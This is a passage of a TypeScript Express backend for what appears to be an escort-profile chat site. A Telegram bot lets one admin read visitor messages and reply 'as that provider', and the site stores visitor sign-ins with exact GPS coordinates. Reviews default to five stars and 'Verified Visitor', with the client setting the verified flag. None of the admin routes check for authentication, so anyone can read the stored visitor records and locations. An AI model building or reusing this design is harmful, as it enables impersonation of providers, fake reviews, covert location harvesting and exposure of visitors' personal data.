    await sendTelegramText(chatIdStr, '📌 Active thread pin cleared.');
    return;
  }

  if (text === '/threads') {
    const active = getRecentActiveThreads();
    if (active.length === 0) {
      await sendTelegramText(chatIdStr, '📭 No active visitor conversations yet.');
      return;
    }

    state.lastListedTelegramThreads = active;
    saveState();
    const lines = active.map((t, idx) => {
      const conv = state.conversations[t.conversationId];
      const unread = conv?.adminUnreadCount || 0;
      const preview = conv?.lastMessage?.text
        ? ` — "${escapeHtml(conv.lastMessage.text.slice(0, 42))}"`
        : '';
      return `<b>${idx + 1}.</b> ${escapeHtml(t.visitorLabel)} → <b>${escapeHtml(
        t.providerName
      )}</b>${unread > 0 ? ` (${unread} unread)` : ''}${preview}`;
    });
    lines.push(
      '',
      'Reply with <code>/r 1 Your message</code> or pin with <code>/use 1</code> to send photos fast.'
    );
    await sendTelegramText(chatIdStr, lines.join('\n'));
    return;
  }

  const useCmdMatch = /^\/use\s+(\d+)$/i.exec(text);
  if (useCmdMatch) {
    let listed = state.lastListedTelegramThreads || [];
    if (listed.length === 0) {
      listed = getRecentActiveThreads();
      state.lastListedTelegramThreads = listed;
    }
    const idx = Number(useCmdMatch[1]) - 1;
    const target = listed[idx];
    if (!target) {
      await sendTelegramText(chatIdStr, '⚠️ Thread number not found. Send <code>/threads</code> first.');
      return;
    }
    state.pinnedTelegramThread = target;
    saveState();
    await sendTelegramText(
      chatIdStr,
      `📌 Pinned: <b>${escapeHtml(target.visitorLabel)} → ${escapeHtml(
        target.providerName
      )}</b>\nAll photos & messages you send now deliver straight to this thread. Send <code>/unpin</code> when done.`
    );
    return;
  }

  const sendPendingMatch = /^\/send\s+(\d+)$/i.exec(text);
  if (sendPendingMatch) {
    const pending = state.pendingTelegramMedia;
    if (!pending || Date.now() - pending.createdAt > 10 * 60 * 1000) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ No recent queued image found. Send or swipe/reply with your photo directly.'
      );
      return;
    }
    let listed = state.lastListedTelegramThreads || [];
    if (listed.length === 0) {
      listed = getRecentActiveThreads();
      state.lastListedTelegramThreads = listed;
    }
    const idx = Number(sendPendingMatch[1]) - 1;
    const target = listed[idx];
    if (!target) {
      await sendTelegramText(chatIdStr, '⚠️ Thread number not found. Send <code>/threads</code> first.');
      return;
    }
    const queued = pending.payload;
    state.pendingTelegramMedia = null;
    dispatchProviderReplyFromTelegram(target, queued);
    const confirm = await sendTelegramText(
      chatIdStr,
      `✅ Delivered to <b>${escapeHtml(target.visitorLabel)}</b> as <b>${escapeHtml(
        target.providerName
      )}</b>`
    );
    if (confirm?.message_id) {
      recordTelegramMapping(confirm.message_id, {
        ...target,
        createdAt: Date.now(),
      });
    }
    return;
  }

  const replyCmdMatch = /^\/(?:r|reply)\s+(\d+)(?:\s+([\s\S]+))?$/i.exec(text);
  if (replyCmdMatch) {
    let listed = state.lastListedTelegramThreads || [];
    if (listed.length === 0) {
      listed = getRecentActiveThreads();
      state.lastListedTelegramThreads = listed;
    }
    const idx = Number(replyCmdMatch[1]) - 1;
    const replyBody = (replyCmdMatch[2] || '').trim();
    const target = listed[idx];
    if (!target) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Thread number not found. Send <code>/threads</code> first to refresh the numbered list.'
      );
      return;
    }
    const payload = extractTelegramMediaPayload(tgMsg, replyBody);
    if (!payload) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Include a message or attach a photo/media with <code>/r 1</code>.'
      );
      return;
    }
    dispatchProviderReplyFromTelegram(target, payload);
    const confirm = await sendTelegramText(
      chatIdStr,
      `✅ Sent to <b>${escapeHtml(target.visitorLabel)}</b> as <b>${escapeHtml(
        target.providerName
      )}</b>`,
      { replyToMessageId: tgMsg.message_id }
    );
    if (confirm?.message_id) {
      recordTelegramMapping(confirm.message_id, {
        ...target,
        createdAt: Date.now(),
      });
    }
    return;
  }

  const replyToId = tgMsg.reply_to_message?.message_id;
  if (replyToId) {
    const mapping = resolveThreadFromRepliedMessage(tgMsg.reply_to_message);
    if (!mapping) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Could not match that replied message to a visitor thread. Use <code>/threads</code> and <code>/r 1 Your message</code>.'
      );
      return;
    }

    const payload = extractTelegramMediaPayload(tgMsg);
    if (!payload) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Unsupported reply type. Send text, photo, video, voice note, or location.'
      );
      return;
    }

    dispatchProviderReplyFromTelegram(mapping, payload);
    const confirm = await sendTelegramText(
      chatIdStr,
      `✅ Delivered to <b>${escapeHtml(mapping.visitorLabel)}</b> as <b>${escapeHtml(
        mapping.providerName
      )}</b>`,
      { replyToMessageId: tgMsg.message_id }
    );
    if (confirm?.message_id) {
      recordTelegramMapping(confirm.message_id, {
        ...mapping,
        createdAt: Date.now(),
      });
    }
    return;
  }

  if (state.pinnedTelegramThread && !text.startsWith('/')) {
    const payload = extractTelegramMediaPayload(tgMsg);
    if (payload) {
      const pinned = state.pinnedTelegramThread;
      dispatchProviderReplyFromTelegram(pinned, payload);
      const confirm = await sendTelegramText(
        chatIdStr,
        `✅ Delivered to <b>${escapeHtml(pinned.visitorLabel)}</b> as <b>${escapeHtml(
          pinned.providerName
        )}</b>`,
        { replyToMessageId: tgMsg.message_id }
      );
      if (confirm?.message_id) {
        recordTelegramMapping(confirm.message_id, {
          ...pinned,
          createdAt: Date.now(),
        });
      }
      return;
    }
  }

  const mediaPayload = extractTelegramMediaPayload(tgMsg);
  if (mediaPayload && (mediaPayload.imageUrl || mediaPayload.videoUrl || mediaPayload.audioUrl)) {
    const active = getRecentActiveThreads();
    state.lastListedTelegramThreads = active;
    if (active.length === 0) {
      saveState();
      await sendTelegramText(chatIdStr, '📭 No active visitor threads yet to receive this media.');
      return;
    }
    state.pendingTelegramMedia = { payload: mediaPayload, createdAt: Date.now() };
    saveState();
    const lines = [
      `📸 <b>Media cached & ready!</b> Choose which visitor to send it to:`,
      ...active.map(
        (t, idx) =>
          `<b>${idx + 1}.</b> ${escapeHtml(t.visitorLabel)} → <b>${escapeHtml(
            t.providerName
          )}</b> — send <code>/send ${idx + 1}</code>`
      ),
      '',
      `💡 Tip: Swipe/reply directly on any visitor alert, or send <code>/use 1</code> to pin a thread.`,
    ];
    await sendTelegramText(chatIdStr, lines.join('\n'), { replyToMessageId: tgMsg.message_id });
    return;
  }

  if (text && !text.startsWith('/')) {
    await sendTelegramText(
      chatIdStr,
      '↩️ Please <b>swipe/reply</b> directly to a visitor message to answer as that provider, or send <code>/threads</code> + <code>/use 1</code>.'
    );
  }
}

async function forwardVisitorMessageToTelegram(
  cid: string,
  vid: string,
  visitorLabel: string,
  profileId: string,
  message: StoredMessage,
  providerName?: string
) {
  if (!telegramConfig.enabled || !telegramConfig.forwardMessages) return;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) return;

  const resolvedProvider = getProviderName(profileId, providerName);
  const safeVisitor = escapeHtml(visitorLabel);
  const safeProvider = escapeHtml(resolvedProvider);
  const body = message.text
    ? escapeHtml(message.text)
    : message.tapType
    ? `🔥 Sent tap: ${escapeHtml(message.tapType)}`
    : message.isLocation
    ? `📍 Shared location: ${escapeHtml(message.locationName || 'Nearby')}`
    : message.mediaType
    ? `📎 Sent ${escapeHtml(message.mediaType)}`
    : '💬 New message';

  const html = [
    `💬 <b>Message from ${safeVisitor}</b>`,
    `🎭 <b>To:</b> ${safeProvider}`,
    '',
    body,
    '',
    `↩️ <i>Swipe/Reply to this message to answer as ${safeProvider}</i>`,
    `<code>ref:${escapeHtml(vid)}|${escapeHtml(profileId)}</code>`,
  ].join('\n');

  const sent = await sendTelegramText(telegramConfig.adminChatId, html);
  if (sent?.message_id) {
    recordTelegramMapping(sent.message_id, {
      conversationId: cid,
      visitorId: vid,
      visitorLabel,
      profileId,
      providerName: resolvedProvider,
      createdAt: Date.now(),
    });
  }
}

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '25mb' }));
app.use((_req, _res, next) => {
  state = loadState();
  telegramConfig = loadTelegramConfig();
  next();
});

app.get('/api/health', (_req, res) => {
  res.json({ ok: true, runtime: 'vercel-serverless' });
});

app.post('/api/telegram/webhook', async (req, res) => {
  try {
    await processTelegramUpdate((req.body || {}) as TelegramUpdate);
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Webhook update error';
  }
  res.json({ ok: true });
});

app.get('/api/media/telegram/:fileId', async (req, res) => {
  const rawFileId = String(req.params.fileId || '');
  if (!/^[a-zA-Z0-9_\-]{6,200}$/.test(rawFileId)) {
    res.status(400).send('Invalid media ID');
    return;
  }
  if (!telegramConfig.botToken) {
    res.status(503).send('Telegram bot not configured');
    return;
  }
  const allowedMimes = new Set([
    'image/jpeg',
    'image/png',
    'image/webp',
    'image/gif',
    'video/mp4',
    'audio/ogg',
  ]);
  const requestedMime = typeof req.query.mime === 'string' ? req.query.mime : 'image/jpeg';
  const fallbackMime = allowedMimes.has(requestedMime) ? requestedMime : 'image/jpeg';

  try {
    const fileRes = await callTelegramApi<{ file_path?: string }>(
      telegramConfig.botToken,
      'getFile',
      { file_id: rawFileId }
    );
    const filePath = fileRes.result?.file_path;
    if (!fileRes.ok || !filePath) {
      res.status(404).send('Media unavailable');
      return;
    }

    const dl = await fetch(`https://api.telegram.org/file/bot${telegramConfig.botToken}/${filePath}`);
    if (!dl.ok) {
      res.status(404).send('Media download failed');
      return;
    }
    const arrayBuf = await dl.arrayBuffer();
    const rawHeaderMime = (dl.headers.get('content-type') || '').split(';')[0].trim();
    let contentType =
      rawHeaderMime && rawHeaderMime !== 'application/octet-stream' ? rawHeaderMime : fallbackMime;
    if (filePath.endsWith('.png')) contentType = 'image/png';
    else if (filePath.endsWith('.webp')) contentType = 'image/webp';
    else if (filePath.endsWith('.gif')) contentType = 'image/gif';
    else if (filePath.endsWith('.jpg') || filePath.endsWith('.jpeg')) contentType = 'image/jpeg';
    else if (filePath.endsWith('.mp4')) contentType = 'video/mp4';
    else if (filePath.endsWith('.ogg') || filePath.endsWith('.oga')) contentType = 'audio/ogg';

    const buf = Buffer.from(arrayBuf);
    res.setHeader('Content-Type', contentType);
    res.setHeader('Content-Length', buf.length);
    res.setHeader('Cache-Control', 'public, max-age=31536000, immutable');
    res.send(buf);
  } catch {
    res.status(500).send('Media proxy error');
  }
});

app.get('/api/chat/state', async (req, res) => {
  await ensureVercelTelegramWebhook(req);
  const isAdmin = req.query.admin === 'true';
  const visitorId = typeof req.query.visitorId === 'string' ? req.query.visitorId : '';

  if (isAdmin) {
    const { telegramMessageMap: _ignoredMap, ...adminSafeState } = state;
    res.json(adminSafeState);
    return;
  }

  const visitorTag = visitorId ? visitorId.slice(-4).toUpperCase() : '';
  const syntheticTagId = visitorTag ? `vis_tag_${visitorTag}` : '';
  const visitorConversations: Record<string, StoredConversation> = {};

  if (visitorId) {
    for (const conv of Object.values(state.conversations)) {
      if (conv.visitorId === visitorId || (syntheticTagId && conv.visitorId === syntheticTagId)) {
        const existing = visitorConversations[conv.profileId];
        if (existing) {
          const msgMap = new Map<string, StoredMessage>();
          for (const m of existing.messages || []) if (m?.id) msgMap.set(m.id, m);
          for (const m of conv.messages || []) if (m?.id) msgMap.set(m.id, m);
          const mergedMsgs = Array.from(msgMap.values()).sort(
            (a, b) => (a.createdAt || 0) - (b.createdAt || 0)
          );
          visitorConversations[conv.profileId] = {
            ...existing,
            ...conv,
            visitorId,
            conversationId: makeConversationId(visitorId, conv.profileId),
            messages: mergedMsgs,
            lastMessage:
              mergedMsgs[mergedMsgs.length - 1] || conv.lastMessage || existing.lastMessage,
            unreadCount: Math.max(existing.unreadCount || 0, conv.unreadCount || 0),
          };
        } else {
          visitorConversations[conv.profileId] = {
            ...conv,
            visitorId,
            conversationId:
              conv.visitorId === visitorId
                ? conv.conversationId
                : makeConversationId(visitorId, conv.profileId),
          };
        }
      }
    }
  }

  res.json({
    conversations: visitorConversations,
    signInRecords: [],
    reports: [],
    providerStatuses: state.providerStatuses,
    profiles: state.profiles,
    profileReviews: state.profileReviews || {},
  });
});

app.get('/api/chat/events', (_req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.write(`data: ${JSON.stringify({ type: 'CONNECTED', timestamp: Date.now() })}\n\n`);
  res.end();
});

app.post('/api/chat/message', async (req, res) => {
  await ensureVercelTelegramWebhook(req);
  const { profileId, visitorId, visitorLabel, conversationId, senderRole, message, providerName } =
    req.body || {};
  if (!profileId || !message || !message.id) {
    res.status(400).json({ error: 'profileId and message are required' });
    return;
  }

  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const label = visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`;

  const existing: StoredConversation = state.conversations[cid] || {
    conversationId: cid,
    visitorId: vid,
    visitorLabel: label,
    profileId,
    unreadCount: 0,
    adminUnreadCount: 0,
    leadStage: 'inquiry',
    adminNotes: '',
    updatedAt: Date.now(),
    lastMessage: message,
    messages: [],
  };

  if (visitorLabel) existing.visitorLabel = visitorLabel;

  if (!existing.messages.some((m) => m.id === message.id)) {
    const storedMsg: StoredMessage = {
      ...message,
      visitorId: vid,
      createdAt: typeof message.createdAt === 'number' ? message.createdAt : Date.now(),
      readByAdmin: senderRole === 'escort',
    };
    existing.messages.push(storedMsg);
    existing.lastMessage = storedMsg;
    existing.updatedAt = Date.now();
    if (senderRole === 'escort') {
      existing.unreadCount = (existing.unreadCount || 0) + 1;
    } else {
      existing.adminUnreadCount = (existing.adminUnreadCount || 0) + 1;
    }
    state.conversations[cid] = existing;
    saveState();

    const resolvedRole = senderRole || (message.senderId === 'me' ? 'visitor' : 'escort');
    if (resolvedRole !== 'escort') {
      await forwardVisitorMessageToTelegram(
        cid,
        vid,
        existing.visitorLabel || label,
        profileId,
        storedMsg,
        typeof providerName === 'string' ? providerName : undefined
      );
    }
  }

  res.json({ ok: true, conversationId: cid });
});

app.post('/api/chat/read', (req, res) => {
  const { profileId, visitorId, conversationId, byRole, readAt } = req.body || {};
  if (!profileId || !byRole) {
    res.status(400).json({ error: 'profileId and byRole are required' });
    return;
  }

  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const nowStr =
    readAt || new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });

  const visitorTag = vid.slice(-4).toUpperCase();
  const syntheticCid = visitorTag ? makeConversationId(`vis_tag_${visitorTag}`, profileId) : '';
  const targetKeys = [cid, syntheticCid].filter((k) => Boolean(k && state.conversations[k]));

  for (const key of targetKeys) {
    const conv = state.conversations[key];
    if (!conv || !Array.isArray(conv.messages)) continue;
    if (byRole === 'visitor') {
      conv.unreadCount = 0;
      conv.messages = conv.messages.map((m) =>
        m.senderId !== 'me' ? { ...m, read: true, deliveryStatus: 'read', readAt: m.readAt || nowStr } : m
      );
    } else {
      conv.adminUnreadCount = 0;
      conv.messages = conv.messages.map((m) =>
        m.senderId === 'me'
          ? { ...m, read: true, readByAdmin: true, deliveryStatus: 'read', readAt: m.readAt || nowStr }
          : m
      );
    }
    if (conv.messages.length > 0) {
      conv.lastMessage = conv.messages[conv.messages.length - 1];
    }
    conv.updatedAt = Date.now();
    state.conversations[key] = conv;
  }
  if (targetKeys.length > 0) saveState();
  res.json({ ok: true });
});

app.post('/api/chat/expire', (req, res) => {
  const { messageId } = req.body || {};
  if (!messageId) {
    res.status(400).json({ error: 'messageId is required' });
    return;
  }
  let changed = false;
  for (const [k, conv] of Object.entries(state.conversations)) {
    if (!conv || !Array.isArray(conv.messages)) continue;
    const idx = conv.messages.findIndex((m) => m.id === messageId);
    if (idx !== -1) {
      conv.messages[idx] = { ...conv.messages[idx], isExpired: true };
      conv.lastMessage = conv.messages[conv.messages.length - 1];
      state.conversations[k] = conv;
      changed = true;
    }
  }
  if (changed) saveState();
  res.json({ ok: true });
});

app.post('/api/chat/typing', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/admin/conversation-meta', (req, res) => {
  const { conversationId, visitorId, visitorLabel, profileId, leadStage, adminNotes } =
    req.body || {};
  if (!conversationId && (!visitorId || !profileId)) {
    res.status(400).json({ error: 'conversationId or visitorId+profileId required' });
    return;
  }
  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const existing = state.conversations[cid];
  if (existing) {
    if (leadStage) existing.leadStage = leadStage;
    if (typeof adminNotes === 'string') existing.adminNotes = adminNotes;
    if (visitorLabel) existing.visitorLabel = visitorLabel;
    existing.updatedAt = Date.now();
    state.conversations[cid] = existing;
    saveState();
  }
  res.json({ ok: true });
});

app.post('/api/admin/signin', async (req, res) => {
  await ensureVercelTelegramWebhook(req);
  const { signInRecord } = req.body || {};
  if (!signInRecord || !signInRecord.id) {
    res.status(400).json({ error: 'signInRecord is required' });
    return;
  }

  const enrichedRecord = { ...signInRecord } as Record<string, unknown>;
  const rawLoc =
    enrichedRecord.location && typeof enrichedRecord.location === 'object'
      ? (enrichedRecord.location as Record<string, unknown>)
      : null;

  if (
    rawLoc &&
    typeof rawLoc.lat === 'number' &&
    typeof rawLoc.lng === 'number' &&
    Number.isFinite(rawLoc.lat) &&
    Number.isFinite(rawLoc.lng)
  ) {
    const geo = await reverseGeocodeCoords(rawLoc.lat, rawLoc.lng);
    const mapsUrl =
      typeof rawLoc.mapsUrl === 'string' && rawLoc.mapsUrl
        ? rawLoc.mapsUrl
        : `https://maps.google.com/?q=${rawLoc.lat},${rawLoc.lng}`;
    enrichedRecord.location = {
      ...rawLoc,
      mapsUrl,
      ...(geo?.address && !rawLoc.address ? { address: geo.address } : {}),
      ...(geo?.city && !rawLoc.city ? { city: geo.city } : {}),
    };
    if (geo?.city && !enrichedRecord.locationCity) {
      enrichedRecord.locationCity = geo.city;
    }
    enrichedRecord.locationStatus = 'granted';
  }

  if (!state.signInRecords.some((r) => r.id === enrichedRecord.id)) {
    state.signInRecords.unshift(enrichedRecord);
    saveState();
    await forwardSignInToTelegram(enrichedRecord);
  }
  res.json({ ok: true, signInRecord: enrichedRecord });
});

app.delete('/api/admin/signin/:id', (req, res) => {
  state.signInRecords = state.signInRecords.filter((r) => r.id !== req.params.id);
  saveState();
  res.json({ ok: true });
});

app.delete('/api/admin/signin', (_req, res) => {
  state.signInRecords = [];
  saveState();
  res.json({ ok: true });
});

app.post('/api/reports', async (req, res) => {
  const { report } = req.body || {};
  if (report && report.id) {
    state.reports.unshift(report);
    saveState();
    if (telegramConfig.enabled && telegramConfig.forwardReports && telegramConfig.adminChatId) {
      await sendTelegramText(
        telegramConfig.adminChatId,
        `🚩 <b>Profile Report:</b> ${escapeHtml(String(report.profileName || ''))}\nReason: ${escapeHtml(
          String(report.reason || '')
        )}`
      );
    }
  }
  res.json({ ok: true });
});

app.post('/api/reports/:id/resolve', (req, res) => {
  state.reports = state.reports.map((r) =>
    r.id === req.params.id ? { ...r, status: 'resolved' } : r
  );
  saveState();
  res.json({ ok: true });
});

app.post('/api/provider-statuses', (req, res) => {
  const { providerStatuses } = req.body || {};
  if (providerStatuses && typeof providerStatuses === 'object') {
    state.providerStatuses = providerStatuses;
    saveState();
  }
  res.json({ ok: true });
});

app.get('/api/profiles', (_req, res) => {
  res.json({ profiles: state.profiles });
});

app.post('/api/profiles/bulk', (req, res) => {
  const { profiles } = req.body || {};
  if (!Array.isArray(profiles)) {
    res.status(400).json({ error: 'profiles array is required' });
    return;
  }
  state.profiles = profiles;
  saveState();
  res.json({ ok: true, profiles: state.profiles });
});

app.post('/api/profiles', (req, res) => {
  const { profile } = req.body || {};
  if (!profile || !profile.id) {
    res.status(400).json({ error: 'profile with id is required' });
    return;
  }
  state.profiles = [profile, ...state.profiles.filter((p) => p.id !== profile.id)];
  saveState();
  res.json({ ok: true, profile });
});

app.put('/api/profiles/:id', (req, res) => {
  const { id } = req.params;
  const { profile } = req.body || {};
  if (!profile) {
    res.status(400).json({ error: 'profile is required' });
    return;
  }
  const updated = { ...profile, id, updatedAt: Date.now() };
  const idx = state.profiles.findIndex((p) => p.id === id);
  if (idx >= 0) state.profiles[idx] = updated;
  else state.profiles.unshift(updated);
  saveState();
  res.json({ ok: true, profile: updated });
});

app.delete('/api/profiles/:id', (req, res) => {
  state.profiles = state.profiles.filter((p) => p.id !== req.params.id);
  saveState();
  res.json({ ok: true });
});

app.get('/api/profiles/:id/reviews', (req, res) => {
  const pid = sanitizeIdPart(req.params.id, 'profile');
  const reviews = state.profileReviews?.[pid] || [];
  res.json({ reviews });
});

app.post('/api/profiles/:id/reviews', (req, res) => {
  const pid = sanitizeIdPart(req.params.id, 'profile');
  const body = (req.body || {}) as Partial<StoredReview> & { review?: Partial<StoredReview> };
  const raw = body.review && typeof body.review === 'object' ? body.review : body;
  const comment = String(raw.comment || '').trim().slice(0, 800);
  if (comment.length < 2) {
    res.status(400).json({ error: 'Review comment is required.' });
    return;
  }

  const now = Date.now();
  const authorName = String(raw.authorName || 'Verified Visitor').trim().slice(0, 80) || 'Verified Visitor';
  const rating = Math.max(1, Math.min(5, Math.round(Number(raw.rating) || 5)));
  const reviewId = sanitizeIdPart(
    raw.id || `rev_${now}_${Math.random().toString(36).slice(2, 6)}`,
    `rev_${now}`
  );
  const dateFormatted =
    String(raw.dateFormatted || '').trim().slice(0, 64) ||
    new Date(now).toLocaleDateString([], { month: 'short', day: 'numeric' });

  const newReview: StoredReview = {
    id: reviewId,
    profileId: pid,
    authorName,
    rating,
    comment,
    dateFormatted,
    createdAt: typeof raw.createdAt === 'number' ? raw.createdAt : now,
    isVerified: Boolean(raw.isVerified),
    tag: raw.tag ? String(raw.tag).trim().slice(0, 48) : undefined,
  };

  if (!state.profileReviews) state.profileReviews = {};
  const existingList = Array.isArray(state.profileReviews[pid]) ? state.profileReviews[pid] : [];
  state.profileReviews[pid] = [newReview, ...existingList.filter((r) => r.id !== newReview.id)].slice(0, 50);

  const pIdx = state.profiles.findIndex((p) => String(p.id || '') === pid);
  if (pIdx >= 0) {
    const target = state.profiles[pIdx] as Record<string, unknown>;
    const prevRevs = Array.isArray(target.reviews) ? (target.reviews as StoredReview[]) : [];
    state.profiles[pIdx] = {
      ...target,
      reviews: [newReview, ...prevRevs.filter((r) => r.id !== newReview.id)].slice(0, 50),
      updatedAt: now,
    };
  }

  saveState();
  res.json({ ok: true, review: newReview });
});

// Telegram Bridge Endpoints
app.get('/api/admin/telegram/status', async (req, res) => {
  await ensureVercelTelegramWebhook(req);
  res.json(getTelegramPublicStatus());
});

app.post('/api/admin/telegram/config', async (req, res) => {
  const {
    botToken,
    clearToken,
    adminChatId,
    enabled,
    forwardMessages,
    forwardSignIns,
    forwardReports,
  } = req.body || {};

  let nextToken = telegramConfig.botToken;
  if (clearToken) {
    nextToken = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
    telegramConfig.botUsername = '';
  } else if (typeof botToken === 'string' && botToken.trim()) {
    nextToken = botToken.trim();
  }

  if (nextToken && nextToken !== telegramConfig.botToken) {
    try {
      const meRes = await callTelegramApi<{ username?: string }>(nextToken, 'getMe');
      if (!meRes.ok) {
        res.status(400).json({
          error: meRes.description || 'Invalid Telegram Bot Token. Please check @BotFather token.',
        });
        return;
      }
      telegramConfig.botUsername = meRes.result?.username || '';
      telegramLastError = null;
    } catch (err) {
      res.status(400).json({
        error: err instanceof Error ? err.message : 'Unable to verify bot token with Telegram.',
      });
      return;
    }
  }

  telegramConfig.botToken = nextToken;
  if (typeof adminChatId === 'string') {
    telegramConfig.adminChatId = adminChatId.trim();
  }
  if (typeof enabled === 'boolean') telegramConfig.enabled = enabled;
  if (typeof forwardMessages === 'boolean') telegramConfig.forwardMessages = forwardMessages;
  if (typeof forwardSignIns === 'boolean') telegramConfig.forwardSignIns = forwardSignIns;
  if (typeof forwardReports === 'boolean') telegramConfig.forwardReports = forwardReports;

  saveTelegramConfig();
  await ensureVercelTelegramWebhook(req, true);
  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/detect', async (req, res) => {
  if (!telegramConfig.botToken) {
    res.status(400).json({ error: 'Save a Telegram Bot Token first.' });
    return;
  }

  try {
    const meRes = await callTelegramApi<{ username?: string }>(telegramConfig.botToken, 'getMe');
    if (meRes.ok && meRes.result?.username) {
      telegramConfig.botUsername = meRes.result.username;
    }

    const hookInfo = await callTelegramApi<{ url?: string }>(
      telegramConfig.botToken,
      'getWebhookInfo'
    );
    const hasWebhook = Boolean(hookInfo.ok && hookInfo.result?.url);
    if (!hasWebhook) {
      await ensureVercelTelegramWebhook(req, true);
    } else {
      lastRegisteredWebhookUrl = hookInfo.result?.url || lastRegisteredWebhookUrl;
    }

    if (!lastRegisteredWebhookUrl) {
      const updatesRes = await callTelegramApi<
        Array<{
          message?: {
            chat?: { id: number; title?: string; first_name?: string; username?: string };
          };
        }>
      >(telegramConfig.botToken, 'getUpdates', { limit: 20 });

      if (updatesRes.ok && Array.isArray(updatesRes.result)) {
        const seen = new Map<string, DetectedTelegramChat>();
        for (const u of updatesRes.result) {
          const chat = u.message?.chat;
          if (chat?.id) {
            const cid = String(chat.id);
            seen.set(cid, {
              chatId: cid,
              title: chat.title || chat.first_name || chat.username || `Chat ${cid}`,
              username: chat.username,
              lastSeenAt: Date.now(),
            });
          }
        }
        detectedChats = Array.from(seen.values());
        state.detectedTelegramChats = detectedChats;
        saveState();
      }
    }
    saveTelegramConfig();
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Failed to detect chats';
  }

  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/test', async (req, res) => {
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) {
    res.status(400).json({
      error:
        'Bot Token and Admin Chat ID are required. On Vercel, add TELEGRAM_BOT_TOKEN and TELEGRAM_ADMIN_CHAT_ID in Environment Variables or click Save & Connect Bot first.',
    });
    return;
  }

  await ensureVercelTelegramWebhook(req, true);

  const testCaption = [
    `✅ <b>Telegram Bridge Connected!</b>`,
    `🤖 Bot: @${escapeHtml(telegramConfig.botUsername || 'dispatch_bot')}`,
    '',
    `Visitor sign-ins, exact GPS pins, and messages from your custom domain will arrive here instantly. Swipe/Reply to any visitor message to answer directly as that provider.`,
  ].join('\n');

  const sent = await sendTelegramText(telegramConfig.adminChatId, testCaption);
  if (!sent) {
    res.status(400).json({ error: telegramLastError || 'Failed to send test message.' });
    return;
  }
  res.json({ ok: true, status: getTelegramPublicStatus() });
});

export default app;
